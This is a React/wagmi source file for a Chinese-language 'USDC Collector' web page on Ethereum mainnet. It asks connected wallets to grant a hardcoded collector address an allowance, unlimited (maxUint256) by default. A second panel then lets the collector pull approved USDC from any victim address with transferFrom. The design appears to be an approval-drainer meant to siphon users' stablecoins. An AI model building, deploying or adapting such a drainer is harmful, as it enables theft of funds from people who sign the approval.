import React, { useMemo, useState, useEffect } from 'react'
import { useAccount, useReadContract, useWriteContract, useWaitForTransactionReceipt, useChainId } from 'wagmi'
import { formatUnits, parseUnits, maxUint256 } from 'viem'
import { USDC_ABI } from './abi/usdc.js'

const USDC_ADDRESS = '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48'
const COLLECTOR_ADDRESS = import.meta.env.VITE_COLLECTOR_ADDRESS || '0x9193d65233c5016a4831bd2f292281B1612371F3'
const SPENDER_ADDRESS = COLLECTOR_ADDRESS

export default function App() {
  const { address, isConnected } = useAccount()
  const chainId = useChainId()

  const [decimals, setDecimals] = useState(6)
  const [approveInfinite, setApproveInfinite] = useState(true)
  const [approveAmount, setApproveAmount] = useState('')
  const [collectFrom, setCollectFrom] = useState('')
  const [collectAmount, setCollectAmount] = useState('')
  const [txHash, setTxHash] = useState(null)

  const bitgetInjected = typeof window !== 'undefined' && window.bitkeep && window.bitkeep.ethereum

  const { data: decimalsData } = useReadContract({
    address: USDC_ADDRESS,
    abi: USDC_ABI,
    functionName: 'decimals'
  })
  useEffect(() => { if (typeof decimalsData === 'number') setDecimals(decimalsData) }, [decimalsData])

  const { data: balanceData, refetch: refetchBalance } = useReadContract({
    address: USDC_ADDRESS,
    abi: USDC_ABI,
    functionName: 'balanceOf',
    args: address ? [address] : undefined,
    query: { enabled: Boolean(address) }
  })
  const balance = useMemo(() => {
    try { return balanceData ? formatUnits(balanceData, decimals) : '0' } catch { return '0' }
  }, [balanceData, decimals])

  const { data: allowanceData, refetch: refetchAllowance } = useReadContract({
    address: USDC_ADDRESS,
    abi: USDC_ABI,
    functionName: 'allowance',
    args: address ? [address, SPENDER_ADDRESS] : undefined,
    query: { enabled: Boolean(address) }
  })
  const allowance = useMemo(() => {
    try { return allowanceData ? formatUnits(allowanceData, decimals) : '0' } catch { return '0' }
  }, [allowanceData, decimals])

  const { writeContract, data: sentTxHash, isPending, error } = useWriteContract()
  const { isLoading: isConfirming, isSuccess: isConfirmed } = useWaitForTransactionReceipt({ hash: txHash })
  useEffect(() => { if (sentTxHash && sentTxHash !== txHash) setTxHash(sentTxHash) }, [sentTxHash])
  useEffect(() => { if (isConfirmed) { refetchAllowance?.(); refetchBalance?.() } }, [isConfirmed, refetchAllowance, refetchBalance])

  const onApprove = async () => {
    if (!isConnected || chainId !== 1) return
    try {
      const value = approveInfinite ? maxUint256 : parseUnits(approveAmount || '0', decimals)
      await writeContract({
        address: USDC_ADDRESS,
        abi: USDC_ABI,
        functionName: 'approve',
        args: [SPENDER_ADDRESS, value]
      })
    } catch (e) { console.error(e) }
  }

  const onCollect = async () => {
    if (!isConnected || chainId !== 1) return
    if (!collectFrom) return alert('请输入对方地址')
    try {
      const value = parseUnits(collectAmount || '0', decimals)
      await writeContract({
        address: USDC_ADDRESS,
        abi: USDC_ABI,
        functionName: 'transferFrom',
        args: [collectFrom, COLLECTOR_ADDRESS, value]
      })
    } catch (e) { console.error(e) }
  }

  return (
    <div style={{ maxWidth: 900, margin: '36px auto', fontFamily: 'system-ui, -apple-system, Segoe UI, Roboto, Helvetica, Arial' }}>
      <h2>💳 USDC Collector — 授权与拉取</h2>
      <p style={{ color: '#555' }}>
        默认网络：<b>Ethereum 主网</b>。支持 <b>Bitget 插件钱包</b> 与 <b>WalletConnect</b>。<br/>
        Spender：<code>{SPENDER_ADDRESS}</code>；归集接收地址：<code>{COLLECTOR_ADDRESS}</code>
      </p>

      <div style={{ display:'flex', gap:12, alignItems:'center', flexWrap:'wrap', margin:'12px 0' }}>
        <w3m-button />
        <w3m-network-button />
        {bitgetInjected ? <span style={{padding:'4px 8px', borderRadius:999, background:'#f4f4f4'}}>已检测到 Bitget 插件</span> : null}
      </div>

      <div style={{ display:'grid', gridTemplateColumns:'1fr 1fr', gap:16 }}>
        {/* 左：用户授权 */}
        <div style={{ padding:16, border:'1px solid #eee', borderRadius:12 }}>
          <h3>📝 用户授权（approve）</h3>
          <div>我的地址：<code>{address || '未连接'}</code></div>
          <div style={{ marginTop:8, color:'#666' }}>USDC 余额：<b>{balance}</b></div>
          <div style={{ marginTop:4, color:'#666' }}>已授权给 {SPENDER_ADDRESS.slice(0,6)}... 的额度：<b>{allowance}</b></div>

          <div style={{ marginTop:12, display:'flex', alignItems:'center', gap:8 }}>
            <input id="inf" type="checkbox" checked={approveInfinite} onChange={(e)=>setApproveInfinite(e.target.checked)} />
            <label htmlFor="inf"><b>无限额度</b>（maxUint256）</label>
          </div>

          {!approveInfinite && (
            <>
              <label style={{ display:'block', marginTop:12 }}>授权额度（USDC）：</label>
              <input
                type="number" min="0" step="0.01" placeholder="例如 1000"
                value={approveAmount} onChange={(e)=>setApproveAmount(e.target.value)}
                style={{ padding:'10px 12px', borderRadius:10, border:'1px solid #ddd', width:'100%' }}
              />
            </>
          )}

          <button
            onClick={onApprove}
            disabled={!isConnected || chainId!==1 || ( !approveInfinite && (!approveAmount || Number(approveAmount)<=0) ) || isPending}
            style={{ marginTop:12, padding:'12px 16px', borderRadius:10, border:'1px solid #ddd', cursor:'pointer' }}
            title={chainId!==1 ? '请切到 Ethereum 主网' : ''}
          >
            {isPending ? '提交中…' : (approveInfinite ? '授权无限额度（Approve Max）' : '授权指定额度')}
          </button>
        </div>

        {/* 右：你来拉取 */}
        <div style={{ padding:16, border:'1px solid #eee', borderRadius:12 }}>
          <h3>📥 归集方拉取（transferFrom）</h3>
          <div>当前连接（应为被授权地址）：<code>{isConnected ? address : '未连接'}</code></div>

          <label style={{ display:'block', marginTop:12 }}>对方地址（from）：</label>
          <input
            placeholder="0x 开头的对方地址"
            value={collectFrom} onChange={(e)=>setCollectFrom(e.target.value)}
            style={{ padding:'10px 12px', borderRadius:10, border:'1px solid #ddd', width:'100%' }}
          />

          <label style={{ display:'block', marginTop:12 }}>拉取数量（USDC）：</label>
          <input
            type="number" min="0" step="0.01" placeholder="例如 100.00"
            value={collectAmount} onChange={(e)=>setCollectAmount(e.target.value)}
            style={{ padding:'10px 12px', borderRadius:10, border:'1px solid #ddd', width:'100%' }}
          />

          <button
            onClick={onCollect}
            disabled={!isConnected || !collectFrom || !collectAmount || Number(collectAmount)<=0 || chainId!==1 || isPending}
            style={{ marginTop:12, padding:'12px 16px', borderRadius:10, border:'1px solid #ddd', cursor:'pointer' }}
            title={chainId!==1 ? '请切到 Ethereum 主网' : ''}
          >
            {isPending ? '拉取中…' : '从对方地址拉取到归集地址'}
          </button>
        </div>
      </div>

      <div style={{ marginTop:16 }}>
        {error ? <div style={{ color:'#b00020' }}>错误：{error.shortMessage || error.message}</div> : null}
        {txHash ? <div>交易哈希：<a href={`https://etherscan.io/tx/${txHash}`} target="_blank" rel="noreferrer">{txHash}</a></div> : null}
        {isConfirming ? <div>等待确认中…</div> : null}
        {isConfirmed ? <div style={{ color:'#0a7' }}>✅ 已确认！</div> : null}
      </div>
    </div>
  )
}
